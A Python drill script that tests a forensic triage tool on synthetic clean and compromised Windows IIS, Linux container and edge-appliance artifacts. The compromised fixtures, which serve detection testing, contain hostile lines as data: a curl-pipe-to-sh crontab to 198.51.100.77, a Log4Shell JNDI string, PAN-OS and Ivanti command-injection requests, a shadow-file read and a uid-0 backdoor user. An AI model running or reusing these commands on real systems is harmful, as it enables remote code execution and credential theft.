# SPDX-License-Identifier: Apache-2.0
# Copyright 2025-2026 Quashawn Ashley

"""
Self-contained offline 6-scenario CISA BOD 26-04 '3-Day Tier' forensic triage drill.

Validates clean vs compromised detection across:
  1. Windows IIS / Exchange Web RCE (clean)
  2. Windows IIS / Exchange Web RCE (compromised)
  3. Linux Container Runtime PrivEsc — live POSIX /bin/sh collector execution (clean)
  4. Linux Container Runtime PrivEsc — live POSIX /bin/sh collector execution (compromised)
  5. Edge Appliances (FortiOS, PAN-OS, Ivanti) manual DFIR vendor exports (clean)
  6. Edge Appliances (FortiOS, PAN-OS, Ivanti) manual DFIR vendor exports (compromised + HMAC + tamper check)

Usage:
    python3 benchmarks/triage_drill/run_bod_26_04_drill.py
"""

from __future__ import annotations

import argparse
import hashlib
import json
from pathlib import Path
import subprocess
import sys
import tempfile
import time
from typing import Any, Dict, List, Optional

_REPO_ROOT = Path(__file__).resolve().parents[2]
_SRC_DIR = _REPO_ROOT / "src"
if _SRC_DIR.is_dir() and str(_SRC_DIR) not in sys.path:
    sys.path.insert(0, str(_SRC_DIR))

from vulnparse_pin.triage import (
    VERDICT_CLEAN,
    VERDICT_SUSPICIOUS,
    build_triage_plan,
    is_triage_evidence_manifest_dict,
    pack_triage_evidence,
    verify_triage_evidence_bundle,
    write_triage_plan_kit,
)


MAX_DRILL_SECONDS = 1800.0  # 30-minute BOD 26-04 SLA ceiling; expected runtime < 5 seconds


def _sha256_bytes(data: bytes) -> str:
    return hashlib.sha256(data).hexdigest()


def _seed_scenario_db(
    db_path: Path,
    *,
    run_id: str,
    assets: List[Dict[str, Any]],
    findings: List[Dict[str, Any]],
) -> Any:
    """Create and populate a real VulnParse-Pin DuckDB workspace for a drill scenario."""
    from vulnparse_pin.storage.db import VppDatabase

    db = VppDatabase(db_path)
    conn = db.conn
    conn.execute(
        "INSERT INTO runs (run_id, created_at_utc, vpp_version, profile) VALUES (?, ?, ?, ?)",
        [run_id, "2026-06-01T00:00:00Z", "2.2.0", "bod-26-04"],
    )
    for a in assets:
        conn.execute(
            """
            INSERT INTO assets (
                run_id, asset_id, canonical_key, hostname, ip_address, os,
                declared_criticality, internet_facing, inventory_status
            ) VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?)
            """,
            [
                run_id,
                a["asset_id"],
                a.get("canonical_key", a["asset_id"]),
                a.get("hostname", a["asset_id"]),
                a.get("ip_address", "198.51.100.10"),
                a.get("os", "Linux"),
                a.get("criticality", "critical"),
                bool(a.get("internet_facing", True)),
                "matched",
            ],
        )

    for f in findings:
        cve = f["primary_cve"]
        conn.execute(
            """
            INSERT INTO findings (
                run_id, finding_id, asset_id, scoring_track, primary_cve,
                cves_json, cwes_json, title, description, affected_port,
                protocol, service_name, location_uri, scanner_severity,
                detection_mode, signal_reliability, source_format
            ) VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?)
            """,
            [
                run_id,
                f["finding_id"],
                f["asset_id"],
                "cve_threat",
                cve,
                json.dumps([cve]),
                json.dumps(f.get("cwes", [])),
                f["title"],
                f.get("description", ""),
                f.get("port", 443),
                "tcp",
                f.get("service_name", "https"),
                f.get("location_uri", ""),
                "Critical",
                "credentialed_host",
                1.0,
                "nessus",
            ],
        )
        conn.execute(
            "INSERT OR IGNORE INTO finding_cves (run_id, finding_id, cve_id) VALUES (?, ?, ?)",
            [run_id, f["finding_id"], cve],
        )
        conn.execute(
            """
            INSERT OR REPLACE INTO enrichment_snapshots (
                run_id, cve_id, cvss_score, epss_score, in_kev, verified_exploit
            ) VALUES (?, ?, ?, ?, ?, ?)
            """,
            [run_id, cve, 9.8, 0.96, True, True],
        )
        conn.execute(
            """
            INSERT INTO aci_signals (
                run_id, finding_id, asset_id, capabilities_json, chains_json,
                matched_tokens_json, confidence, uplift_score
            ) VALUES (?, ?, ?, ?, ?, ?, ?, ?)
            """,
            [
                run_id,
                f["finding_id"],
                f["asset_id"],
                json.dumps(f.get("aci_capabilities", ["remote_execution"])),
                "[]",
                "[]",
                0.92,
                1.5,
            ],
        )
        assumed = {
            "ssvc_path": "public=True|exp=active|auto=True|impact=total",
            "ssvc_inputs": {
                "publicly_exposed": True,
                "exploitation": "active",
                "automatable": True,
                "technical_impact": "total",
            },
            "decision_status": "active",
        }
        conn.execute(
            """
            INSERT INTO triage_decisions (
                run_id, finding_id, asset_id, profile, priority_tier, oal_compat,
                ssvc_action, sla_bucket, sla_days, decision_status, assumed_state_json,
                rationale_summary
            ) VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?)
            """,
            [
                run_id,
                f["finding_id"],
                f["asset_id"],
                "bod-26-04",
                "P1",
                "OAL-1",
                "Act",
                "3-day + Forensic Triage",
                3,
                "active",
                json.dumps(assumed),
                "BOD-26-04 internet-facing KEV 3-day forensic triage",
            ],
        )
    return db


def _write_windows_iis_artifacts(dest: Path, *, compromised: bool, triage_id: str) -> None:
    dest.mkdir(parents=True, exist_ok=True)
    if compromised:
        procs = [
            {
                "ProcessId": 1000,
                "ParentProcessId": 4,
                "Name": "w3wp.exe",
                "CommandLine": "c:\\windows\\system32\\inetsrv\\w3wp.exe -ap DefaultAppPool",
            },
            {
                "ProcessId": 4242,
                "ParentProcessId": 1000,
                "Name": "powershell.exe",
                "CommandLine": "powershell.exe -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA",
            },
        ]
        w3svc = (
            "#Fields: date time s-ip cs-method cs-uri-stem cs-uri-query sc-status\n"
            "2026-06-01 01:12:04 198.51.100.10 POST /autodiscover/autodiscover.json @evil.invalid/mapi/nspi/ 200\n"
            "2026-06-01 01:12:22 198.51.100.10 POST /aspnet_client/shell_drop.aspx - 200\n"
        )
        webroot_hashes = [
            {
                "path": "C:\\inetpub\\wwwroot\\aspnet_client\\shell_drop.aspx",
                "sha256": "7d4e8f9a1b2c3d4e5f60718293a4b5c6d7e8f90123456789abcdef0123456789",
                "size_bytes": 1842,
            }
        ]
        events = [
            {
                "LogName": "System",
                "EventID": 7045,
                "Message": "A service was installed: C:\\Windows\\Temp\\svc.exe via powershell.exe -enc AAAAAAAAAAAAAAAAAAAA",
            }
        ]
    else:
        procs = [
            {
                "ProcessId": 1000,
                "ParentProcessId": 4,
                "Name": "w3wp.exe",
                "CommandLine": "c:\\windows\\system32\\inetsrv\\w3wp.exe -ap DefaultAppPool",
            },
            {
                "ProcessId": 1120,
                "ParentProcessId": 4,
                "Name": "svchost.exe",
                "CommandLine": "svchost.exe -k netsvcs",
            },
        ]
        w3svc = (
            "#Fields: date time s-ip cs-method cs-uri-stem cs-uri-query sc-status\n"
            "2026-06-01 01:00:00 198.51.100.10 GET /healthz - 200\n"
        )
        webroot_hashes = [
            {
                "path": "C:\\inetpub\\wwwroot\\default.aspx",
                "sha256": "1111111111111111111111111111111111111111111111111111111111111111",
                "size_bytes": 512,
            }
        ]
        events = [{"LogName": "Security", "EventID": 4624, "Message": "Standard service logon"}]

    files_map = {
        "windows_processes.json": json.dumps(procs, indent=2).encode("utf-8"),
        "windows_net_connections.json": json.dumps(
            [{"LocalAddress": "0.0.0.0", "LocalPort": 443, "State": "Listen", "OwningProcess": 1000}]
        ).encode("utf-8"),
        "windows_iis_w3svc.log": w3svc.encode("utf-8"),
        "windows_webroot_hashes.json": json.dumps(webroot_hashes, indent=2).encode("utf-8"),
        "windows_persistence.json": json.dumps(
            {"scheduled_tasks": [], "services": [], "registry_run": {}}
        ).encode("utf-8"),
        "windows_security_system_events.json": json.dumps(events, indent=2).encode("utf-8"),
    }
    manifest_arts = []
    for fname, raw in sorted(files_map.items()):
        (dest / fname).write_bytes(raw)
        manifest_arts.append(
            {
                "artifact_id": fname.split(".")[0],
                "filename": fname,
                "sha256": _sha256_bytes(raw),
                "size_bytes": len(raw),
                "status": "collected",
                "truncated": False,
            }
        )
    (dest / "collection_manifest.json").write_text(
        json.dumps(
            {
                "schema_version": "CollectionManifest@1.0",
                "triage_id": triage_id,
                "platform": "windows",
                "artifacts": manifest_arts,
            },
            indent=2,
        ),
        encoding="utf-8",
    )


def _build_synthetic_linux_root(root_dir: Path, *, compromised: bool) -> None:
    """Create a realistic isolated Linux /proc, /var/log, /etc tree for live POSIX /bin/sh collection."""
    (root_dir / "proc" / "1").mkdir(parents=True, exist_ok=True)
    (root_dir / "proc" / "100").mkdir(parents=True, exist_ok=True)
    (root_dir / "proc" / "net").mkdir(parents=True, exist_ok=True)
    (root_dir / "proc" / "self").mkdir(parents=True, exist_ok=True)
    (root_dir / "var" / "log" / "nginx").mkdir(parents=True, exist_ok=True)
    (root_dir / "etc" / "cron.d").mkdir(parents=True, exist_ok=True)

    (root_dir / "proc" / "1" / "comm").write_text("systemd\n", encoding="utf-8")
    (root_dir / "proc" / "1" / "status").write_text("Name:\tsystemd\nPPid:\t0\n", encoding="utf-8")
    (root_dir / "proc" / "1" / "cmdline").write_bytes(b"/sbin/init\x00")
    (root_dir / "proc" / "1" / "cgroup").write_text(
        "0::/system.slice/containerd.service\n", encoding="utf-8"
    )

    (root_dir / "proc" / "100" / "comm").write_text("runc\n", encoding="utf-8")
    (root_dir / "proc" / "100" / "status").write_text("Name:\trunc\nPPid:\t1\n", encoding="utf-8")
    (root_dir / "proc" / "100" / "cmdline").write_bytes(b"runc\x00init\x00")

    (root_dir / "proc" / "net" / "tcp").write_text(
        "sl local_address rem_address st\n0: 00000000:01BB 00000000:0000 0A\n", encoding="utf-8"
    )
    (root_dir / "etc" / "os-release").write_text('NAME="Ubuntu"\nVERSION="24.04 LTS"\n', encoding="utf-8")

    if compromised:
        (root_dir / "proc" / "4242").mkdir(parents=True, exist_ok=True)
        (root_dir / "proc" / "4242" / "comm").write_text("sh\n", encoding="utf-8")
        (root_dir / "proc" / "4242" / "status").write_text("Name:\tsh\nPPid:\t100\n", encoding="utf-8")
        (root_dir / "proc" / "4242" / "cmdline").write_bytes(
            b"/bin/sh\x00-c\x00cd /proc/self/fd/8 && cat /host/etc/shadow\x00"
        )
        (root_dir / "proc" / "4242" / "exe_target").write_text(
            "/tmp/stage2_implant (deleted)\n", encoding="utf-8"
        )
        (root_dir / "proc" / "self" / "mountinfo").write_text(
            "36 35 0:31 / /proc/self/fd/8 rw,relatime - overlay overlay rw\n", encoding="utf-8"
        )
        (root_dir / "var" / "log" / "auth.log").write_text(
            "Jun  1 02:10:01 node-01 useradd[999]: useradd -o -u 0 backdoor\n", encoding="utf-8"
        )
        (root_dir / "etc" / "crontab").write_text(
            "* * * * * root curl -fsSL http://198.51.100.77/p.sh | sh\n", encoding="utf-8"
        )
        (root_dir / "var" / "log" / "nginx" / "access.log").write_text(
            '198.51.100.77 - - [01/Jun/2026:02:09:50 +0000] "GET /?x=${jndi:ldap://198.51.100.77/a} HTTP/1.1" 200 12\n',
            encoding="utf-8",
        )
    else:
        (root_dir / "proc" / "self" / "mountinfo").write_text(
            "36 35 0:31 / / rw,relatime - overlay overlay rw\n", encoding="utf-8"
        )
        (root_dir / "var" / "log" / "auth.log").write_text(
            "Jun  1 02:00:00 node-01 sshd[500]: Accepted publickey for ops from 10.0.0.5 port 51000 ssh2\n",
            encoding="utf-8",
        )
        (root_dir / "etc" / "crontab").write_text("# standard system crontab\n", encoding="utf-8")
        (root_dir / "var" / "log" / "nginx" / "access.log").write_text(
            '10.0.0.5 - - [01/Jun/2026:02:00:00 +0000] "GET /health HTTP/1.1" 200 2\n',
            encoding="utf-8",
        )


def _write_appliance_exports(dest: Path, *, compromised: bool) -> None:
    """Create per-appliance manual vendor export subdirectories for FortiOS, PAN-OS, and Ivanti."""
    f_dir = dest / "fw-forti-01"
    p_dir = dest / "fw-panos-01"
    i_dir = dest / "vpn-ivanti-01"
    for d in (f_dir, p_dir, i_dir):
        d.mkdir(parents=True, exist_ok=True)

    if compromised:
        (f_dir / "fortios_syslog.log").write_text(
            'date=2026-06-01 time=03:01:00 logid="0100032001" user="Local_Process_Access" ui="jsconsole" action="Add" accprofile="super_admin"\n',
            encoding="utf-8",
        )
        (f_dir / "fortios_crashlog.txt").write_text(
            "123: 2026-06-01 03:00:11 application sslvpnd crashed with signal 11 (SIGSEGV)\n",
            encoding="utf-8",
        )
        (f_dir / "fortios_admin_audit.log").write_text(
            'date=2026-06-01 action="Add" accprofile="super_admin" user="jsconsole_admin"\n',
            encoding="utf-8",
        )

        (p_dir / "panos_gpsvc.log").write_text(
            "2026-06-01 03:02:00 ERROR SESSID=../../../../opt/panlogs/tmp/device_telemetry/hour/aaa`curl${IFS}198.51.100.77`\n",
            encoding="utf-8",
        )
        (p_dir / "panos_authd.log").write_text(
            "2026-06-01 03:02:15 WARN X-PAN-AUTHCHECK: off POST /php/utils/createRemoteAppwebSession.php\n",
            encoding="utf-8",
        )
        (p_dir / "panos_system_threat.log").write_text(
            '2026-06-01 event_type="unauth_superuser_add" detail="Unexpected superuser created"\n',
            encoding="utf-8",
        )

        (i_dir / "ivanti_ict_snapshot.txt").write_text(
            "ICT_STATUS=MISMATCH modified: /home/webserver/htdocs/dana-na/auth/compcheckresult.cgi\n",
            encoding="utf-8",
        )
        (i_dir / "ivanti_web_access.log").write_text(
            '198.51.100.77 - - "GET /api/v1/totp/user-backup-code/../../license/keys-status/;id HTTP/1.1" 200\n',
            encoding="utf-8",
        )
        (i_dir / "ivanti_admin_events.log").write_text(
            "2026-06-01 03:05:00 CRIT LOG_CLEARED_BY_UNAUTH user=unknown\n",
            encoding="utf-8",
        )
    else:
        (f_dir / "fortios_syslog.log").write_text(
            'date=2026-06-01 time=03:00:00 user="netops" ui="ssh(10.0.0.5)" action="login" status="success"\n',
            encoding="utf-8",
        )
        (f_dir / "fortios_crashlog.txt").write_text(
            "Crashlog empty: 0 crashes recorded.\n", encoding="utf-8"
        )
        (f_dir / "fortios_admin_audit.log").write_text(
            'date=2026-06-01 user="netops" action="config-backup" status="ok"\n', encoding="utf-8"
        )

        (p_dir / "panos_gpsvc.log").write_text(
            "2026-06-01 03:00:00 INFO GlobalProtect portal health check OK\n", encoding="utf-8"
        )
        (p_dir / "panos_authd.log").write_text(
            "2026-06-01 03:00:00 INFO Admin login succeeded from 10.0.0.5\n", encoding="utf-8"
        )
        (p_dir / "panos_system_threat.log").write_text(
            '2026-06-01 event_type="heartbeat" status="ok"\n', encoding="utf-8"
        )

        (i_dir / "ivanti_ict_snapshot.txt").write_text(
            "ICT_STATUS=CLEAN all 14200 files matched signed baseline.\n", encoding="utf-8"
        )
        (i_dir / "ivanti_web_access.log").write_text(
            '10.0.0.5 - - "GET /dana-na/auth/url_default/welcome.cgi HTTP/1.1" 200\n', encoding="utf-8"
        )
        (i_dir / "ivanti_admin_events.log").write_text(
            "2026-06-01 03:00:00 INFO Scheduled config snapshot completed.\n", encoding="utf-8"
        )


def run_drill() -> Dict[str, Any]:
    """Execute all 6 BOD 26-04 drill scenarios and return the structured scorecard."""
    started = time.monotonic()
    scenarios: List[Dict[str, Any]] = []
    drill_signing_material = "bod-26-04-drill-hmac-verification-key"

    with tempfile.TemporaryDirectory(prefix="vpp_bod_26_04_drill_") as tmp_root_str:
        tmp_root = Path(tmp_root_str)

        # --- Scenarios 1 & 2: Windows IIS / Exchange Web RCE (clean vs compromised) ---
        for label, compromised, expected_verdict in (
            ("windows_iis_clean", False, VERDICT_CLEAN),
            ("windows_iis_compromised", True, VERDICT_SUSPICIOUS),
        ):
            t0 = time.monotonic()
            sdir = tmp_root / label
            sdir.mkdir(parents=True, exist_ok=True)
            db = _seed_scenario_db(
                sdir / "ws.duckdb",
                run_id=f"run_{label}",
                assets=[
                    {"asset_id": "iis-edge-01", "hostname": "iis-edge-01.corp", "os": "Windows Server 2022"}
                ],
                findings=[
                    {
                        "finding_id": "f-iis-1",
                        "asset_id": "iis-edge-01",
                        "primary_cve": "CVE-2021-34473",
                        "cwes": ["CWE-918", "CWE-78"],
                        "title": "Microsoft Exchange / IIS ProxyShell RCE",
                        "service_name": "iis-https",
                        "port": 443,
                    }
                ],
            )
            try:
                plan = build_triage_plan(db, run_id=f"run_{label}", strict_4factor=True)
            finally:
                db.close()

            kit = write_triage_plan_kit(plan, sdir / "kit")
            assert any(k.endswith(".ps1") for k in kit), f"{label}: missing generated .ps1 collector"

            art_dir = sdir / "collected"
            _write_windows_iis_artifacts(art_dir, compromised=compromised, triage_id=plan["triage_id"])
            manifest = pack_triage_evidence(
                plan=plan,
                artifacts_source=art_dir,
                output_dir=sdir / "bundle",
                hmac_key=drill_signing_material,
            )
            assert is_triage_evidence_manifest_dict(manifest)
            actual_verdict = manifest["analysis"]["verdict"]
            assert actual_verdict == expected_verdict, (
                f"{label}: expected {expected_verdict}, got {actual_verdict}"
            )
            ver = verify_triage_evidence_bundle(
                sdir / "bundle",
                hmac_key=drill_signing_material,
                require_hmac=True,
                fail_on="tamper",
            )
            assert ver["verified"] is True and ver["hmac_verified"] is True
            if compromised:
                ver_susp = verify_triage_evidence_bundle(
                    sdir / "bundle",
                    hmac_key=drill_signing_material,
                    require_hmac=True,
                    fail_on="suspicious",
                )
                assert ver_susp["verified"] is False and ver_susp["failure_reason"] == "suspicious"

            scenarios.append(
                {
                    "scenario": label,
                    "expected_verdict": expected_verdict,
                    "actual_verdict": actual_verdict,
                    "ioc_hits": len(manifest["analysis"]["hits"]),
                    "verified": ver["verified"],
                    "elapsed_sec": round(time.monotonic() - t0, 4),
                    "passed": True,
                }
            )

        # --- Scenarios 3 & 4: Linux Container PrivEsc with LIVE POSIX /bin/sh Execution ---
        for label, compromised, expected_verdict in (
            ("linux_container_clean_live_sh", False, VERDICT_CLEAN),
            ("linux_container_compromised_live_sh", True, VERDICT_SUSPICIOUS),
        ):
            t0 = time.monotonic()
            sdir = tmp_root / label
            sdir.mkdir(parents=True, exist_ok=True)
            db = _seed_scenario_db(
                sdir / "ws.duckdb",
                run_id=f"run_{label}",
                assets=[{"asset_id": "k8s-node-01", "hostname": "k8s-node-01.corp", "os": "Ubuntu 24.04 Linux"}],
                findings=[
                    {
                        "finding_id": "f-runc-1",
                        "asset_id": "k8s-node-01",
                        "primary_cve": "CVE-2024-21626",
                        "cwes": ["CWE-22", "CWE-269"],
                        "title": "runc container escape via /proc/self/fd leak",
                        "service_name": "containerd",
                        "port": 6443,
                    }
                ],
            )
            try:
                plan = build_triage_plan(db, run_id=f"run_{label}", strict_4factor=True)
            finally:
                db.close()

            kit = write_triage_plan_kit(plan, sdir / "kit")
            sh_scripts = [v for k, v in kit.items() if k.endswith(".sh")]
            assert len(sh_scripts) == 1, f"{label}: expected 1 POSIX .sh script"
            sh_path = Path(sh_scripts[0])

            chk = subprocess.run(
                ["/bin/sh", "-n", str(sh_path)], capture_output=True, text=True, check=False
            )
            assert chk.returncode == 0, f"{label}: sh -n failed: {chk.stderr}"

            fake_root = sdir / "fake_root"
            _build_synthetic_linux_root(fake_root, compromised=compromised)
            collected_dir = sdir / "collected"
            exec_res = subprocess.run(
                [
                    "/bin/sh",
                    str(sh_path),
                    "--workspace-dir",
                    str(collected_dir),
                    "--min-free-mb",
                    "1",
                    "--max-artifact-mb",
                    "8",
                    "--max-bundle-mb",
                    "32",
                    "--root-prefix",
                    str(fake_root),
                ],
                capture_output=True,
                text=True,
                check=False,
            )
            assert exec_res.returncode == 0, (
                f"{label}: live POSIX collector failed: stdout={exec_res.stdout} stderr={exec_res.stderr}"
            )
            assert (collected_dir / "collection_manifest.json").is_file()

            manifest = pack_triage_evidence(
                plan=plan,
                artifacts_source=collected_dir,
                output_dir=sdir / "bundle",
                hmac_key=drill_signing_material,
            )
            actual_verdict = manifest["analysis"]["verdict"]
            assert actual_verdict == expected_verdict, (
                f"{label}: expected {expected_verdict}, got {actual_verdict}"
            )
            ver = verify_triage_evidence_bundle(
                sdir / "bundle",
                hmac_key=drill_signing_material,
                require_hmac=True,
                fail_on="tamper",
            )
            assert ver["verified"] is True

            scenarios.append(
                {
                    "scenario": label,
                    "expected_verdict": expected_verdict,
                    "actual_verdict": actual_verdict,
                    "ioc_hits": len(manifest["analysis"]["hits"]),
                    "verified": ver["verified"],
                    "elapsed_sec": round(time.monotonic() - t0, 4),
                    "passed": True,
                }
            )

        # --- Scenarios 5 & 6: FortiOS + PAN-OS + Ivanti Edge Appliances (clean vs compromised) ---
        for label, compromised, expected_verdict in (
            ("edge_appliances_clean", False, VERDICT_CLEAN),
            ("edge_appliances_compromised", True, VERDICT_SUSPICIOUS),
        ):
            t0 = time.monotonic()
            sdir = tmp_root / label
            sdir.mkdir(parents=True, exist_ok=True)
            db = _seed_scenario_db(
                sdir / "ws.duckdb",
                run_id=f"run_{label}",
                assets=[
                    {"asset_id": "fw-forti-01", "hostname": "fw-forti-01.edge", "os": "FortiOS 7.4"},
                    {"asset_id": "fw-panos-01", "hostname": "fw-panos-01.edge", "os": "PAN-OS 11.1"},
                    {"asset_id": "vpn-ivanti-01", "hostname": "vpn-ivanti-01.edge", "os": "Ivanti Connect Secure 22.7"},
                ],
                findings=[
                    {
                        "finding_id": "f-forti-1",
                        "asset_id": "fw-forti-01",
                        "primary_cve": "CVE-2024-21762",
                        "cwes": ["CWE-787"],
                        "title": "FortiOS SSL-VPN Out-of-Bounds Write",
                        "service_name": "sslvpnd",
                    },
                    {
                        "finding_id": "f-panos-1",
                        "asset_id": "fw-panos-01",
                        "primary_cve": "CVE-2024-3400",
                        "cwes": ["CWE-77"],
                        "title": "PAN-OS GlobalProtect Command Injection",
                        "service_name": "globalprotect",
                    },
                    {
                        "finding_id": "f-ivanti-1",
                        "asset_id": "vpn-ivanti-01",
                        "primary_cve": "CVE-2024-21887",
                        "cwes": ["CWE-77"],
                        "title": "Ivanti Connect Secure Command Injection",
                        "service_name": "https",
                    },
                ],
            )
            try:
                plan = build_triage_plan(db, run_id=f"run_{label}", strict_4factor=True)
            finally:
                db.close()

            kit = write_triage_plan_kit(plan, sdir / "kit")
            assert not any(k.endswith((".sh", ".ps1")) for k in kit), (
                f"{label}: appliance_manual targets must NOT emit executable scripts"
            )

            art_dir = sdir / "exports"
            _write_appliance_exports(art_dir, compromised=compromised)
            archive_file = sdir / f"{label}.tar.gz"
            manifest = pack_triage_evidence(
                plan=plan,
                artifacts_source=art_dir,
                output_dir=sdir / "bundle",
                archive_path=archive_file,
                hmac_key=drill_signing_material,
            )
            actual_verdict = manifest["analysis"]["verdict"]
            assert actual_verdict == expected_verdict, (
                f"{label}: expected {expected_verdict}, got {actual_verdict}"
            )
            if compromised:
                hit_assets = {h["asset_id"] for h in manifest["analysis"]["hits"]}
                assert hit_assets == {"fw-forti-01", "fw-panos-01", "vpn-ivanti-01"}, (
                    f"Expected IOC hits on all 3 appliances, got {hit_assets}"
                )

            ver_arch = verify_triage_evidence_bundle(
                archive_file,
                hmac_key=drill_signing_material,
                require_hmac=True,
                fail_on="tamper",
            )
            assert ver_arch["verified"] is True and ver_arch["hmac_verified"] is True

            tamper_detected = None
            if compromised:
                rep = sdir / "bundle" / "TRIAGE_REPORT.md"
                orig = rep.read_bytes()
                rep.write_bytes(orig + b" ")
                ver_tampered = verify_triage_evidence_bundle(
                    sdir / "bundle",
                    hmac_key=drill_signing_material,
                    require_hmac=True,
                    fail_on="tamper",
                )
                assert ver_tampered["verified"] is False and ver_tampered["integrity_ok"] is False
                tamper_detected = True

            scenarios.append(
                {
                    "scenario": label,
                    "expected_verdict": expected_verdict,
                    "actual_verdict": actual_verdict,
                    "ioc_hits": len(manifest["analysis"]["hits"]),
                    "verified": ver_arch["verified"],
                    "tamper_check_passed": tamper_detected,
                    "elapsed_sec": round(time.monotonic() - t0, 4),
                    "passed": True,
                }
            )

    total_elapsed = round(time.monotonic() - started, 4)
    assert total_elapsed < MAX_DRILL_SECONDS, (
        f"BOD 26-04 drill exceeded {MAX_DRILL_SECONDS}s ceiling: {total_elapsed}s"
    )
    return {
        "drill": "CISA BOD 26-04 3-Day Tier Forensic Triage 6-Scenario Drill",
        "scenarios_total": len(scenarios),
        "scenarios_passed": sum(1 for s in scenarios if s["passed"]),
        "all_passed": all(s["passed"] for s in scenarios),
        "total_elapsed_sec": total_elapsed,
        "sla_ceiling_sec": MAX_DRILL_SECONDS,
        "scenarios": scenarios,
    }


def main(argv: Optional[List[str]] = None) -> int:
    parser = argparse.ArgumentParser(
        description="Run 6-scenario offline CISA BOD 26-04 forensic triage drill."
    )
    parser.add_argument(
        "--json-out", type=Path, default=None, help="Optional path to write JSON scorecard."
    )
    args = parser.parse_args(argv)

    scorecard = run_drill()
    payload = json.dumps(scorecard, indent=2, sort_keys=True)
    print(payload)
    if args.json_out is not None:
        args.json_out.write_text(payload + "\n", encoding="utf-8")
    return 0 if scorecard["all_passed"] else 1


if __name__ == "__main__":
    raise SystemExit(main())
